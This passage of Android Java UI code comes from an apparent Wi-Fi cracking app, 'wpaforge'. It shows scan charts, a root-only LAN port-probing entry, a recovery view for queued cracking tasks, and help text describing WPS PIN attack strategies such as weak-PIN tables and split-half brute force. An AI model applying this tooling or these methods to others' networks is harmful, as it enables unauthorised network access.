                ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        // 10px 而不是 6px：第三轮截图里「ch 5 · 6」与「1 台」仍贴得偏近。
        // 最右列现在只剩「-21」这种短数字，多留 4px 不会把它挤爆。
        cellLp.rightMargin = px(10);
        box.setLayoutParams(cellLp);
        // **居中对齐**（2026-11-21 UI 专项，截图发现）。
        //
        // 左对齐时「ch 5 · 7」会填满它那格（weight 1.35 更宽），
        // 紧贴下一格的「0 台」，读起来像「ch 5 · 7 0 台」一个数字。
        // 居中后每格内容向自己中心靠，格与格之间自然留出空白。
        TextView l = new TextView(this);
        l.setText(label);
        l.setTextSize(AmberTheme.FS_MICRO);
        l.setTextColor(AmberTheme.TEXT_FAINT);
        l.setGravity(Gravity.CENTER_HORIZONTAL);
        /* 标签也要单行 + 省略（2026-12-05，真机虚拟屏实测）。
         * 英文 "Busiest" / "Open" 比中文「最挤」「未加密」宽得多，
         * 不设 singleLine 时会被挤成两行甚至竖排（截图里
         * "Very weak 3" 就是这样变成竖条的）。 */
        l.setSingleLine(true);
        l.setEllipsize(android.text.TextUtils.TruncateAt.END);
        TextView v = new TextView(this);
        v.setText(value);
        v.setTextSize(AmberTheme.FS_MONO);
        v.setTextColor(AmberTheme.TEXT);
        v.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        v.setSingleLine(true);
        v.setGravity(Gravity.CENTER_HORIZONTAL);
        v.setEllipsize(android.text.TextUtils.TruncateAt.END);
        box.addView(l);
        box.addView(v);
        return box;
    }

    private void buildObserveTab() {
        // ① 扫描卡：雷达放进卡片，中心数字仍由 RadarSweep 自己画
        LinearLayout radarCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        radar = new RadarSweep(this);
        // 头部行：左＝状态（最后更新 / 系统限流倒计时），右＝重新扫描。
        // 系统对 startScan 有约 30 秒的频率限制，按钮必须**如实反映**能不能按，
        // 否则用户点了没反应，只会以为软件坏了。
        radarStatus = new TextView(this);
        radarStatus.setTextSize(AmberTheme.FS_SMALL);
        radarStatus.setTextColor(AmberTheme.TEXT_DIM);
        radarStatus.setSingleLine(true);
        radarStatus.setEllipsize(android.text.TextUtils.TruncateAt.END);
        radarStatus.setGravity(Gravity.CENTER_VERTICAL);
        radarStatus.setPadding(px(2), px(2), px(2), px(8));
        LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        hlp.bottomMargin = px(4);
        radarStatus.setLayoutParams(hlp);
        radarCard.addView(radarStatus);

        radarCard.addView(radar, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, px(224)));
        radar.setCenterText(L.s("扫描中", "Scanning"),
                L.s("正在探测周边网络", "Probing nearby networks"));
        // 雷达盘上只留信道标（盘面太窄，文字和点抢位置怎么调都是输），
        // dBm 刻度与频段含义做成盘下的图例；再配一行关键数字，
        // 免得这张卡除了一个圆盘之外什么都没说。
        radarCard.addView(radarLegend());
        radarStatsBox = new LinearLayout(this);
        radarStatsBox.setOrientation(LinearLayout.HORIZONTAL);
        radarStatsBox.setPadding(0, px(8), 0, 0);
        radarCard.addView(radarStatsBox);
        LinearLayout.LayoutParams rcp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rcp.bottomMargin = px(AmberTheme.GAP_CARD);
        pageObserve.addView(radarCard, rcp);

        observeNotice = new TextView(this);
        observeNotice.setTextSize(AmberTheme.FS_BODY);
        observeNotice.setTextColor(DANGER);
        observeNotice.setLineSpacing(px(4), 1f);
        observeNotice.setBackground(roundBg(AmberTheme.DANGER_SOFT_BG, AmberTheme.RADIUS_CARD));
        observeNotice.setPadding(px(14), px(12), px(14), px(12));
        observeNotice.setVisibility(View.GONE);
        LinearLayout.LayoutParams onlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        onlp.bottomMargin = px(AmberTheme.GAP_CARD);
        pageObserve.addView(observeNotice, onlp);

        // ② 网络侦察入口：终端式局域网设备探测（需 root）。
        // 大胶囊按钮改为**卡片行**（标题 + 副标题 + ›）：与设置页/审计页同一套行结构，
        // 页面上不再出现"一个占满屏幕宽度的按钮"。回调与入口一字未改。
        LinearLayout reconCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        LinearLayout reconRow = new LinearLayout(this);
        reconRow.setOrientation(LinearLayout.VERTICAL);
        reconRow.setBackground(io.github.wlmosv_png.wpaforge.ui.UiKit.ripple(
                AmberTheme.CARD, dp(AmberTheme.RADIUS_CHIP)));
        reconRow.setPadding(0, px(2), 0, px(2));
        reconCard.addView(reconRow);

        TextView reconTitle = new TextView(this);
        reconTitle.setText(L.s("网络侦察", "LAN recon") + "   ›");
        reconTitle.setTextSize(AmberTheme.FS_BODY + 1f);
        reconTitle.setTextColor(TEXT);
        reconTitle.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        reconRow.addView(reconTitle);

        TextView reconSub = new TextView(this);
        reconSub.setText(L.s("探测当前 WiFi 网段里的设备与开放端口（需 root）",
                "Probe devices and open ports on the current WiFi subnet (root)"));
        reconSub.setTextSize(AmberTheme.FS_LABEL);
        reconSub.setTextColor(AmberTheme.TEXT_FAINT);
        reconSub.setLineSpacing(px(3), 1f);
        LinearLayout.LayoutParams rslp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rslp.topMargin = px(3);
        reconRow.addView(reconSub, rslp);

        reconRow.setOnClickListener(v -> {
            try {
                startActivity(new android.content.Intent(this,
                        io.github.wlmosv_png.wpaforge.ui.LanProbeActivity.class));
            } catch (Throwable t) {
                Toast.makeText(this, "无法打开: " + t.getMessage(),
                        Toast.LENGTH_SHORT).show();
            }
        });
        LinearLayout.LayoutParams rclp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rclp.bottomMargin = px(AmberTheme.GAP_CARD);
        pageObserve.addView(reconCard, rclp);

        // ③ 信号分布
        pageObserve.addView(sectionLabel(L.s("信号分布", "Signal distribution")));
        LinearLayout barsCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        signalBoard = new LinearLayout(this);
        signalBoard.setOrientation(LinearLayout.VERTICAL);
        barsCard.addView(signalBoard);
        LinearLayout.LayoutParams bcp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        bcp.bottomMargin = px(AmberTheme.GAP_CARD);
        pageObserve.addView(barsCard, bcp);

        // ④ 信道占用：横向条，一眼看出哪个信道空、哪个挤
        pageObserve.addView(sectionLabel(L.s("信道占用", "Channel occupancy")));
        LinearLayout chanCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        channelBars = new ChannelBars(this);
        chanCard.addView(channelBars, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        LinearLayout.LayoutParams ccp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        ccp.bottomMargin = px(AmberTheme.GAP_CARD);
        pageObserve.addView(chanCard, ccp);

        // 建议卡：标题单独一行（琥珀小字），正文才是建议内容
        LinearLayout adviceBox = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        adviceTitle = AmberTheme.label(this, L.s("信道建议", "CHANNEL ADVICE"));
        adviceTitle.setTextColor(ACCENT);
        adviceBox.addView(adviceTitle);
        adviceCard = new TextView(this);
        adviceCard.setTextSize(AmberTheme.FS_BODY);
        adviceCard.setTextColor(TEXT);
        adviceCard.setLineSpacing(px(5), 1f);
        LinearLayout.LayoutParams atlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        atlp.topMargin = px(6);
        adviceBox.addView(adviceCard, atlp);
        adviceBox.setVisibility(View.GONE);
        LinearLayout.LayoutParams alp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        alp.bottomMargin = px(AmberTheme.GAP_CARD);
        adviceBox.setLayoutParams(alp);
        adviceBoxRef = adviceBox;
        pageObserve.addView(adviceBox);

        // ⑤ 本机已存 WiFi：一行卡片，点开看详情
        pageObserve.addView(sectionLabel(L.s("本机已存 WiFi", "Saved Wi-Fi on this device")));
        savedWifiCard = new TextView(this);
        savedWifiCard.setTextSize(AmberTheme.FS_BODY);
        savedWifiCard.setTextColor(TEXT);
        savedWifiCard.setLineSpacing(px(5), 1f);
        savedWifiCard.setBackground(roundBgStroked(AmberTheme.CARD, AmberTheme.EDGE, AmberTheme.RADIUS_CARD, 0.8f));
        savedWifiCard.setPadding(px(AmberTheme.PAD_H), px(AmberTheme.PAD_V),
                px(AmberTheme.PAD_H), px(AmberTheme.PAD_V));
        LinearLayout.LayoutParams swlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        swlp.bottomMargin = px(AmberTheme.GAP_CARD);
        savedWifiCard.setLayoutParams(swlp);
        savedWifiCard.setOnClickListener(v -> showSavedWifi());
        pageObserve.addView(savedWifiCard);
        updateSavedWifiCard();

        // ⑥ 发现网络
        pageObserve.addView(sectionLabel(L.s("发现网络", "Networks found")));

        // 筛选行
        HorizontalScrollView filterBar = new HorizontalScrollView(this);
        filterBar.setHorizontalScrollBarEnabled(false);
        LinearLayout fb = new LinearLayout(this);
        fb.setOrientation(LinearLayout.HORIZONTAL);
        fb.setPadding(0, 0, 0, px(10));
        fb.addView(filterChip(L.s("全部", "All"), FILTER_ALL));
        fb.addView(filterChip(L.s("加密", "Secured"), FILTER_SECURE));
        fb.addView(filterChip(L.s("开放", "Open"), FILTER_OPEN));
        fb.addView(filterChip(L.s("隐藏 SSID", "Hidden SSID"), FILTER_HIDDEN));
        // WPS 专项：wpsSupported 一直在解析但从没展示过。
        // 这个筛选把开了 WPS 的 AP 单独列出来。
        fb.addView(filterChip("WPS", FILTER_WPS));
        filterBar.addView(fb);
        pageObserve.addView(filterBar);
        renderFilterChips();

        netList = new LinearLayout(this);
        netList.setOrientation(LinearLayout.VERTICAL);
        pageObserve.addView(netList);

        // 立即渲染一遍缓存（回到该页时不至于空白）
        renderRecords(lastRecords);
        if (scanner != null) {
            observeNotice.setVisibility(View.GONE);
            scanner.start();
        }
    }

    private static final int FILTER_ALL = 0, FILTER_SECURE = 1,
            FILTER_OPEN = 2, FILTER_HIDDEN = 3, FILTER_WPS = 4;
    private int netFilter = FILTER_ALL;
    private LinearLayout filterRow;
    /** 筛选片集合（下标与 {@link #filterChipModes} 对齐，用于刷新选中态）。 */
    private final java.util.List<TextView> filterChips = new java.util.ArrayList<>();
    private final java.util.List<Integer> filterChipModes = new java.util.ArrayList<>();
    /** 信道建议卡的容器（有建议才显示）与它的标题。 */
    private LinearLayout adviceBoxRef;
    private TextView adviceTitle;

    /**
     * 筛选片。选中态＝实心琥珀 + 深色字；未选中＝暗底 + 描边 + 弱字。
     *
     * <p>改版前这里没有任何选中反馈：点了「开放」之后片子长得一模一样，
     * 用户只能靠列表内容猜当前生效的是哪个筛选。
     */
    private TextView filterChip(String label, int mode) {
        TextView t = new TextView(this);
        t.setText(label);
        t.setTextSize(AmberTheme.FS_BODY);
        t.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        t.setPadding(px(14), px(9), px(14), px(9));
        t.setOnClickListener(v -> {
            netFilter = mode;
            renderFilterChips();
            renderRecords(lastRecords);
        });
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.rightMargin = px(6);
        t.setLayoutParams(lp);
        filterChips.add(t);
        filterChipModes.add(mode);
        return t;
    }

    /** 按当前 netFilter 刷新筛选片外观。 */
    private void renderFilterChips() {
        for (int i = 0; i < filterChips.size(); i++) {
            TextView t = filterChips.get(i);
            boolean on = filterChipModes.get(i) == netFilter;
            t.setTextColor(on ? ON_ACCENT : AmberTheme.TEXT_DIM);
            t.setBackground(on
                    ? io.github.wlmosv_png.wpaforge.ui.UiKit.ripple(
                            ACCENT, dp(AmberTheme.RADIUS_CHIP))
                    : io.github.wlmosv_png.wpaforge.ui.UiKit.rippleStroked(
                            AmberTheme.CARD_2, BTN_2ND_EDGE, dp(AmberTheme.RADIUS_CHIP), dp(0.8f)));
        }
    }

    private boolean passFilter(NetRecord r) {
        switch (netFilter) {
            case FILTER_WPS:
                return r.wpsSupported;
            case FILTER_SECURE:
                return r.security != NetRecord.Security.OPEN
                        && r.security != NetRecord.Security.WEP;
            case FILTER_OPEN:
                return r.security == NetRecord.Security.OPEN
                        || r.security == NetRecord.Security.WEP;
            case FILTER_HIDDEN:
                return r.isHidden();
            default:
                return true;
        }
    }

    /**
     * 小节标题：琥珀小字 + 拉开字距。
     *
     * <p>改版前是灰色正文色，页面上六段内容连成一片，滚动时看不出"这是新的一段"。
     * 现在统一走 {@link AmberTheme} 的强调色与字号档位（五个页面共用这一个方法，
     * 所以观感天然一致）。
     */
    /**
     * 刷新「恢复状态」卡片（1.9.28）。
     *
     * <p>每条记录给三件事：它是什么（目标 / 阶段 / 重试次数）、为什么失败、
     * 以及三个动作（重试恢复 / 清理记录 / 查看详情）。
     */
    /**
     * 队列隔离恢复：二次确认后执行 resolveQuarantine，并刷新界面。
     * 恢复完成（或失败）都以弹窗明确报告结果 —— 绝不静默。
     */
    private void confirmResolveQuarantine(
            final io.github.wlmosv_png.wpaforge.audit.TaskQueue.Role role) {
        String what = role == io.github.wlmosv_png.wpaforge.audit.TaskQueue.Role.BASE
                ? L.s("主文件（较新的一份）", "the base file")
                : L.s("备份文件", "the backup file");
        /* U-03 统一（2026-12-05）：系统 AlertDialog → NetDialog。 */
        final io.github.wlmosv_png.wpaforge.ui.NetDialog qd =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("确认恢复队列", "Restore queue"),
                        L.s("确定用 " + what + " 恢复队列吗？\n"
                                        + "另一份会保留为 .notchosen-<时间>，不会删除。",
                                "Restore the queue from " + what + "?\n"
                                        + "The other copy is kept as .notchosen-<ts>, not deleted."));
        qd.show();
        qd.setPositive(L.s("恢复", "Restore"),
                        dd -> new Thread(() -> {
                            final io.github.wlmosv_png.wpaforge.audit.TaskQueue.ReadResult r =
                                    io.github.wlmosv_png.wpaforge.audit.TaskQueue
                                            .resolveQuarantine(this, role);
                            runOnUiThread(() -> {
                                if (r.state == io.github.wlmosv_png.wpaforge.audit
                                        .TaskQueue.ReadState.COMPLETE) {
                                    android.widget.Toast.makeText(this,
                                            L.s("队列已恢复，共 " + r.tasks.size() + " 条任务",
                                                    "Queue restored, " + r.tasks.size() + " tasks"),
                                            android.widget.Toast.LENGTH_LONG).show();
                                } else {
                                    io.github.wlmosv_png.wpaforge.ui.NetDialog.info(this,
                                            L.s("恢复失败", "Restore failed"), r.detail);
                                }
                                refreshRestoreCard();
                            });
                        }, "wpaforge-resolve-quarantine").start());
        qd.setNegative(L.s("取消", "Cancel"), null);
    }

    private void refreshRestoreCard() {
        if (restoreList == null || restoreSummary == null) return;
        restoreList.removeAllViews();

        // ---- 队列隔离态（P0-2e）：必须先于 WiFi 配置恢复展示 ----
        // 此前队列被隔离时，这里只显示「没有待处理的恢复记录」，用户完全看不到
        // 队列已拒绝读写、任务永不消费的真相。隔离信息来自 TaskQueue.quarantineInfo。
        io.github.wlmosv_png.wpaforge.audit.TaskQueue.QuarantineInfo qi =
                io.github.wlmosv_png.wpaforge.audit.TaskQueue.quarantineInfo(this);
        if (qi != null) {
            TextView qTitle = new TextView(this);
            qTitle.setText(L.s("⚠ 队列数据待恢复 —— 破解任务已暂停消费",
                    "⚠ Queue data needs recovery - task consumption paused"));
            qTitle.setTextSize(AmberTheme.FS_TITLE);
            qTitle.setTextColor(0xFFFFB300);
            restoreList.addView(qTitle);

            StringBuilder qs = new StringBuilder();
            qs.append(L.s("队列文件存在两份数据（主文件与备份），无法自动判断哪份可信。",
                    "Both queue.json and its backup exist; which one is authoritative cannot be decided automatically."))
              .append('\n')
              .append(L.s("主文件 ", "base "))
              .append(qi.baseSize < 0 ? "?" : String.valueOf(qi.baseSize))
              .append("B")
              .append(qi.baseParsable
                      ? L.s(" · 可解析 " + qi.baseTaskCount + " 条任务",
                            " · parses " + qi.baseTaskCount + " tasks")
                      : L.s(" · 无法解析", " · unparsable"))
              .append('\n')
              .append(L.s("备份文件 ", "bak "))
              .append(qi.bakSize < 0 ? "?" : String.valueOf(qi.bakSize))
              .append("B")
              .append(qi.bakParsable
                      ? L.s(" · 可解析 " + qi.bakTaskCount + " 条任务",
                            " · parses " + qi.bakTaskCount + " tasks")
                      : L.s(" · 无法解析", " · unparsable"))
              .append('\n')
              .append(L.s("请选择要恢复的一份。未被选中的会保留为 .notchosen-<时间>。",
                    "Pick one to restore; the other is kept as .notchosen-<ts>."));

            TextView qDetail = new TextView(this);
            qDetail.setText(qs.toString());
            qDetail.setTextSize(AmberTheme.FS_BODY);
            qDetail.setTextColor(TEXT_DIM);
            qDetail.setLineSpacing(px(4), 1f);
            restoreList.addView(qDetail);

            // 恢复按钮：主文件 / 备份
            LinearLayout qBtns = new LinearLayout(this);
            qBtns.setOrientation(LinearLayout.HORIZONTAL);
            android.widget.Button qBase = new android.widget.Button(this);
            qBase.setText(L.s("恢复主文件", "Restore base"));
            qBase.setOnClickListener(v -> confirmResolveQuarantine(
                    io.github.wlmosv_png.wpaforge.audit.TaskQueue.Role.BASE));
            android.widget.Button qBak = new android.widget.Button(this);
            qBak.setText(L.s("恢复备份", "Restore backup"));
            qBak.setOnClickListener(v -> confirmResolveQuarantine(
                    io.github.wlmosv_png.wpaforge.audit.TaskQueue.Role.BAK));
            qBtns.addView(qBase);
            qBtns.addView(qBak);
            restoreList.addView(qBtns);
            // 有隔离态时仍继续渲染 WiFi 配置恢复记录，但不显示「没有待处理」的误导文案
            restoreSummary.setText(L.s("⚠ 队列数据待恢复（见上方）",
                    "⚠ Queue data needs recovery (see above)"));
            for (io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.Row r :
                    io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.rows()) {
                restoreList.addView(restoreRow(r));
            }
            return;
        }

        restoreSummary.setText(io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.summary());
        java.util.List<io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.Row> rows =
                io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.rows();
        if (rows.isEmpty()) {
            TextView hint = new TextView(this);
            hint.setText(L.s("没有待处理的恢复记录。任务收尾会先把原配置加密记下来，"
                            + "跑完再用它把网络配置放回去并回读确认 —— 目标不在覆盖范围内、"
                            + "此刻连着别的网，都不算恢复失败。",
                    "No pending restore records. Each run snapshots the original config first and "
                            + "puts it back afterwards with a read-back check; being out of range is "
                            + "not treated as a restore failure."));
            hint.setTextSize(AmberTheme.FS_BODY);
            hint.setTextColor(AmberTheme.TEXT_FAINT);
            hint.setLineSpacing(px(4), 1f);
            restoreList.addView(hint);
            return;
        }
        for (final io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.Row r : rows) {
            restoreList.addView(restoreRow(r));
        }
    }

    /** 单条恢复记录：一行摘要 + 原因 + 三个动作。 */
    private View restoreRow(final io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.Row r) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackground(roundBgStatic(AmberTheme.SUNKEN, AmberTheme.RADIUS_CHIP));
        box.setPadding(px(14), px(12), px(14), px(12));

        TextView title = new TextView(this);
        title.setText(r.line());
        title.setTextSize(AmberTheme.FS_TITLE);
        title.setTextColor(TEXT);
        box.addView(title);

        TextView meta = new TextView(this);
        StringBuilder sb = new StringBuilder();
        sb.append(L.s("任务 ", "task ")).append(
                r.entry.taskId == null || r.entry.taskId.isEmpty() ? "?" : r.entry.taskId);
        if (r.entry.bssid != null && !r.entry.bssid.isEmpty()) {
            sb.append(" · ").append(r.entry.bssid);
        }
        sb.append(" · ").append(L.s("最近尝试 ", "last try ")).append(r.lastAttemptText);
        sb.append(" · ").append(L.s("剩余重试 ", "retries left ")).append(r.remaining);
        if (r.entry.residualRisk) {
            sb.append(" · ").append(L.s("可能有候选残留", "possible residual config"));
        }
        meta.setText(sb.toString());
        meta.setTextSize(AmberTheme.FS_STATE);
        meta.setTextColor(AmberTheme.TEXT_FAINT);
        meta.setLineSpacing(px(3), 1f);
        box.addView(meta, topGap(4));

        String why = r.reason();
        if (!why.isEmpty()) {
            TextView rsn = new TextView(this);
            rsn.setText(why);
            rsn.setTextSize(AmberTheme.FS_BODY);
            rsn.setTextColor(r.needsHuman ? DANGER : TEXT_DIM);
            rsn.setLineSpacing(px(3), 1f);
            box.addView(rsn, topGap(4));
        }

        LinearLayout acts = new LinearLayout(this);
        acts.setOrientation(LinearLayout.HORIZONTAL);
        // 三键**等宽 + 短文案**。
        // 旧写法三个按钮都是 WRAP_CONTENT：最右边那个被挤窄，文字折成两行、
        // 高度高出另外两个一截，整行看着是歪的。
        Button retry = AmberTheme.action(this, dp, L.s("重试", "Retry"), AmberTheme.BTN_PRIMARY);
        retry.setSingleLine(true);
        retry.setOnClickListener(v -> doRetryRestore(r));
        Button clear = AmberTheme.action(this, dp, L.s("清理", "Clear"), AmberTheme.BTN_NEUTRAL);
        clear.setSingleLine(true);
        clear.setOnClickListener(v -> confirmDiscardRestore(r));
        Button detail = AmberTheme.action(this, dp, L.s("详情", "Info"), AmberTheme.BTN_NEUTRAL);
        detail.setSingleLine(true);
        detail.setOnClickListener(v -> showRestoreDetail(r));
        acts.addView(retry, equalWeight(0));
        acts.addView(clear, equalWeight(px(8)));
        acts.addView(detail, equalWeight(px(8)));
        box.addView(acts, topGap(10));
        return box;
    }

    /**
     * 行内等宽控件参数（weight=1）。
     *
     * <p>配合短文案与 {@code setSingleLine(true)}，同一行的按钮才会等高、不折行 ——
     * 恢复状态卡片里那三个动作按钮就靠它排整齐。
     */
    private LinearLayout.LayoutParams equalWeight(int leftMarginPx) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        lp.leftMargin = leftMarginPx;
        return lp;
    }

    /** 手动重试恢复（后台线程跑 shell，回来后刷新卡片）。 */
    private void doRetryRestore(final io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.Row r) {
        appendLog(L.s("手动重试恢复：", "manual restore retry: ") + r.line());
        new Thread(() -> {
            final io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.RetryResult res =
                    io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.retryNow(r.entry);
            ui.post(() -> {
                appendLog((res.ok ? "✓ " : "✗ ") + res.message);
                Toast.makeText(this, res.message, Toast.LENGTH_LONG).show();
                refreshRestoreCard();
            });
        }, "wpaforge-restore-retry").start();
    }

    /** 清理记录：先只读安全检查 + 备份，再删；文案必须说清“不等于恢复配置”。 */
    private void confirmDiscardRestore(final io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.Row r) {
        new Thread(() -> {
            final io.github.wlmosv_png.wpaforge.audit.ConfigRestorer.Safety safe =
                    io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.safety(r.entry);
            /* U-03 统一（2026-12-05）：系统 AlertDialog → NetDialog。
             * 「清理」会删记录（虽先备份），用 setDanger 表达风险。 */
            ui.post(() -> {
                final io.github.wlmosv_png.wpaforge.ui.NetDialog cd =
                        new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                                L.s("清理恢复记录", "Discard restore record"),
                                L.s("清理只删除这条恢复记录（会先备份），"
                                                + "不会改动系统里的网络配置 —— 因此不等于“恢复原 Wi-Fi 配置”。\n\n当前状态：",
                                        "Discarding only removes this record (a backup is written first); it does "
                                                + "NOT touch the network config, so it is not a restore.\n\nNow: ")
                                        + safe.describe());
                cd.setNegative(L.s("取消", "Cancel"), null);
                cd.setDanger(L.s("清理", "Discard"), dd -> new Thread(() -> {
                    final io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.DiscardResult res =
                            io.github.wlmosv_png.wpaforge.audit.RestoreAdmin
                                    .discard(MainActivity.this, r.entry);
                    ui.post(() -> {
                        appendLog((res.removed ? "✓ " : "✗ ") + res.message);
                        Toast.makeText(this, res.message, Toast.LENGTH_LONG).show();
                        refreshRestoreCard();
                    });
                }, "wpaforge-restore-discard").start());
                cd.show();
            });
        }, "wpaforge-restore-safety").start();
    }

    /** 查看详情：把记录的字段摊开（密文只显示长度，不显示内容）。 */
    private void showRestoreDetail(final io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.Row r) {
        io.github.wlmosv_png.wpaforge.audit.RestoreJournal.Entry e = r.entry;
        StringBuilder sb = new StringBuilder();
        sb.append(L.s("目标: ", "target: ")).append(e.ssid).append('\n');
        if (e.bssid != null && !e.bssid.isEmpty()) {
            sb.append("BSSID: ").append(e.bssid).append('\n');
        }
        sb.append(L.s("任务: ", "task: ")).append(e.taskId).append('\n');
        sb.append(L.s("阶段: ", "stage: ")).append(e.stageLabel())
                .append(" (").append(e.stage).append(")\n");
        sb.append(L.s("尝试: ", "attempts: ")).append(e.attempts).append('/')
                .append(io.github.wlmosv_png.wpaforge.audit.RestoreJournal.MAX_ATTEMPTS)
                .append(L.s("，最近 ", ", last ")).append(r.lastAttemptText).append('\n');
        sb.append(L.s("写回确认: ", "write-back confirmed: "))
                .append(e.writeBackConfirmed ? L.s("是", "yes") : L.s("否", "no")).append('\n');
        sb.append(L.s("观察到的连接: ", "connection observed: "))
                .append(e.connObserved ? L.s("已连上", "connected") : L.s("未观察到", "not seen"))
                .append(L.s("，有效 IP: ", ", valid IP: "))
                .append(e.ipObserved ? L.s("有", "yes") : L.s("无", "no")).append('\n');
        sb.append(L.s("候选残留风险: ", "residual risk: "))
                .append(e.residualRisk ? L.s("可能有", "possible") : L.s("无", "none")).append('\n');
        sb.append(L.s("原 netId: ", "original netId: ")).append(e.originalNetId)
                .append(L.s("，原口令: ", ", passphrase: "))
                .append(e.canReadd()
                        ? L.s("已加密保存(长度 ", "sealed (len ")
                            + e.sealedPsk.length() + ")"
                        : L.s("不可用", "unavailable"))
                .append('\n');
        if (e.failDetail != null && !e.failDetail.isEmpty()) {
            sb.append(L.s("失败详情: ", "failure: ")).append(e.failDetail).append('\n');
        }
        if (e.armedAt > 0) {
            sb.append(L.s("登记时间: ", "armed at: "))
                    .append(new java.text.SimpleDateFormat("MM-dd HH:mm:ss", java.util.Locale.US)
                            .format(new java.util.Date(e.armedAt))).append('\n');
        }
        sb.append(L.s("记录文件: ", "file: "))
                .append(io.github.wlmosv_png.wpaforge.audit.RestoreStoreFile.path(this));
        io.github.wlmosv_png.wpaforge.ui.NetDialog.info(this,
                L.s("恢复记录详情", "Restore record details"), sb.toString());
    }

    /**
     * WPS PIN 弱点攻击 —— 问号帮助。
     *
     * <p>用项目统一的 {@link io.github.wlmosv_png.wpaforge.ui.NetDialog#textInfo} 打开，
     * 与其它功能页风格一致（不再用默认丑陋弹窗）。内容面向普通用户，不承诺成功率。
     */
    private void showWpsHelpDialog() {
        boolean zh = L.s("a", "b").equals("a");
        String body = zh
            ? "1. WPS PIN 是什么\n"
            + "   WPS（Wi-Fi Protected Setup）是路由器为方便用户连网提供的快捷配对方式。"
            + "其中一种方式要求输入一个 8 位数字 PIN。\n\n"
            + "2. PIN 弱点在哪里\n"
            + "   这 8 位中，第 8 位是前 7 位的校验位，不是随机信息；而且部分厂商会用 MAC 地址、"
            + "机型等可预测的信息推导出默认 PIN。因此理论上不需要穷举全部一亿种组合。\n\n"
            + "3. 四种策略分别是什么\n"
            + "   · 厂商算法：按目标 MAC/机型推导厂商可能使用的默认 PIN（有来源规则）。\n"
            + "   · 内置弱 PIN 表：常见的出厂默认 / 弱值（约 65 条）。\n"
            + "   · 我的列表：你自己导入的候选（从文件或粘贴）。\n"
            + "   · 拆半：先试前 4 位（1 万次）再试后 3 位（1 千次）。次数仍然很大、耗时很长。\n\n"
            + "4. 每种策略的适用条件与局限\n"
            + "   ⚠ 关键区别（两件独立的事）：\n"
            + "   · 策略能不能跑 = 这条策略有没有数据。厂商算法依赖 OUI/序列号规则，"
            + "我的列表依赖你导入的内容 —— 它们可能一上来就说「无数据」；"
            + "内置弱 PIN 表与拆半不依赖任何数据，所以总能跑。\n"
            + "   · 目标能不能打 = 目标是否在配对窗口、是否接受 PIN —— "
            + "这跟用哪条策略无关。\n"
            + "   所以：厂商算法说「无数据」不代表目标不可攻击；"
            + "拆半跑起来也不代表目标就能打。\n\n"
            + "5. 扫描到 WPS，不代表一定能验证\n"
            + "   “这个路由器广播了 WPS 信息”和“它现在允许我们从外部试 PIN”是两件事。"
            + "很多路由器默认关闭外部 PIN 输入，或只在按下机身上的 WPS 键后的短窗口内开放。\n\n"
            + "6. 本机 Root / 通道正常，不代表目标支持相关能力\n"
            + "   Root 和 supplicant 通道正常，只说明“本机具备执行条件”；"
            + "目标 AP 是否接受 PIN、是否处于配对待机，是目标自己决定的。\n\n"
            + "7. 未知 / 未验证 / 失败 / 成功分别代表什么\n"
            + "   · 未知：还没读到证据，不能下结论。\n"
